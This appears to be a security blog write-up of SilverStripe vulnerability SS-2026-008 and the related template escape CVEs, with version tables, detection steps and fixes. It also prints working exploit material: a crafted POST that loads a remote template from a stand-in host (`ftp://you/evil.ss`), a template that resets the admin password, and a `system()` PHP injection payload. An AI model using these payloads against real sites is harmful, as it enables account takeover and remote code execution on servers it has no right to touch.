---
date: '2026-12-12T00:00:00+13:00'
draft: false
title: 'SilverStripe SS-2026-008 and the <%t %> Template Escape'
---
*One unauthenticated POST to admin takeover, and RCE on older versions.*

SilverStripe shipped SS-2026-008 in November 2026 (CVSS 9.1, "unauthenticated RCE via form
submissions"). It's really two bugs with two patches, and you only get full RCE when both are
unpatched.

## Bug #1: SS-2026-008, unauthenticated SSTI

It's two flaws chained. First, form submissions run an `action_<name>` POST field as a method of
that name, and the vulnerable code never checked that method was an allowed form action, so any
public method on the Form was callable with no auth. Sending `action_setTemplate` makes the handler
call `$form->setTemplate($yourVars)`, pinning your whole parameter array as the form's template (just
a per-render property, nothing persisted). Second, when the form renders, the loader walks that
array, treats any value ending in `.ss` as a path, and its file-exists check accepted URL schemes. So
you slip one arbitrary parameter holding `ftp://you/evil.ss` into the same POST and the loader
fetches and compiles your remote template. SilverStripe fixed both at once: an allowed-action check
on the dispatch, and a scheme check in the loader. Now you control a rendered template.

That by itself isn't code execution. Your template can call real methods like `$changePassword` or
`$List`, but only methods already in scope. Enough to reset the admin password and read any DB table,
not to call `system()`. For a real shell you'd need a gadget: an existing method you can reach from
the template that writes a file or runs a command. Without one it's a unauthenticated SSTI, not RCE.
The vendor still calls it "RCE" maybe because it feeds Bug #2.

```
POST /Security/login/default/LoginForm/httpSubmission/forTemplate HTTP/1.1
Host: target

SecurityID=<someval>&action_setTemplate=1&T=ftp://you/evil.ss
```

evil.ss
```
<% loop $List('SilverStripe\Security\Member').filter('Email','admin@site') %>$changePassword('new')<% end_loop %>
```
Reset the hash, log in. Works on any version of the template engine.

## Bug #2: the `<%t %>` escape (CVE-2026-54718 / 54721)

One quoting mistake. PHP single quotes print text as-is; double quotes run anything hidden inside.
The compiler that converts .ss into PHP wraps the `<%t %>` text in double quotes, so `{${system('id')}}` runs instead of
printing.

```
<%t X "{${'system'('id')}}" %>      ->      uid=33(www-data)....
```

It pasted your text straight into the generated PHP, double-quoted:

```php
$res['php'] .= ",$sub[text]";
```

Arbitrary PHP at compile time. The fix emits it single-quoted, so the text stays inert. RCE needs
two things: a sink that renders a `<%t %>` you control, and a still-vulnerable parser. Patched
parser, you stop at admin takeover.

## Vulnerable versions

SS-2026-008 (the SSTI): anything below the 24 Nov 2026 releases. Framework 4.13.45, 5.0.24, 5.1.24,
5.2.23, 5.3.24, 5.4.31, 6.0.17, 6.1.17, 6.2.15, 6.3.10, and template-engine 1.0.3.

The `<%t %>` escape is a different list, pulled from the parser source:

| Package / branch | Vulnerable | Fixed |
|---|---|---|
| `template-engine` (CMS 6) | 1.0.0 only | 1.0.1 |
| `framework` 5.4 | ≤ 5.4.29 | 5.4.30 |
| `framework` 4.13 / 5.0 / 5.1 / 5.2 / 5.3 | every release, incl. the Nov tags | never fixed |

The last row matters. The `<%t %>` fix only landed on 5.4 and the CMS 6 template-engine package,
never on 4.13 or 5.0–5.3. A site on 5.3.24 or 4.13.45, fully patched for SS-2026-008, still carries
the arbitrary-PHP bug, so anything that renders user input as a template there is a straight shot to
RCE. That escape also surfaced in two authenticated module fields: UserForms (CVE-2026-54721) and
AdvancedWorkflow (CVE-2026-54718).

## Checking a target

If you're on the server, pull the versions and compare to the tables:
```
composer show silverstripe/framework silverstripe/template-engine
```

Black-box, probe the login form. Take a normal login POST to `/Security/login/default/LoginForm`
(with its CSRF token) and rename the action field from `action_doLogin` to `action_setTemplate`. A
patched target refuses it:

```
Action "setTemplate" not allowed on form (Class: "SilverStripe\Security\MemberAuthenticator\MemberLoginForm")
```
No such error means the action dispatched and the auth half is open.

For the `<%t %>` escape, version is the whole answer: patched means template-engine ≥ 1.0.1 (CMS 6)
or framework ≥ 5.4.30 (CMS 5.4), and every 4.13 / 5.0–5.3 is vulnerable regardless. Check the engine,
not the module version.

 Full PoC & labs within this repo: [SS-2026-008-PoC](https://github.com/beckhamsterz/SS-2026-008-PoC).

## Fixing it

Framework to the versions above and template-engine ≥ 1.0.3. For the `<%t %>` escape, template-engine
≥ 1.0.1 or framework ≥ 5.4.30. CMS 4 and 5.0–5.3 have no fixed release, so upgrade to 5.4.30+/6.x or
patch the parser. Stuck: lock `/Security` and `/admin` to trusted IPs and disable `allow_url_fopen`.

Links:
- [GitHub PoC](https://github.com/beckhamsterz/SS-2026-008-PoC)
- [SS-2026-008](https://www.silverstripe.org/download/security-releases/ss-2026-008)
- [November patches for SS-2026-008 for unauth ssti](https://www.silverstripe.org/blog/critical-silverstripe-cms-security-patches-november-2026)
- [June patches for template escape](https://www.silverstripe.org/blog/silverstripe-cms-security-patches-june-2026)
- [CVE-2026-54721](https://www.silverstripe.org/download/security-releases/cve-2026-54721)
- [CVE-2026-54718](https://www.silverstripe.org/download/security-releases/cve-2026-54718)
- [SS-2026-008 v6 framework patch](https://github.com/silverstripe/silverstripe-framework/pull/12077/changes/31af9f37906c96bc295dab651482c9f119f8be46)
- [SS-2026-008 v6 template engine patch](https://github.com/silverstripe/silverstripe-template-engine/pull/30/changes/b1fcfe3f7c97da0001d8cb624d15d33f19e829df)

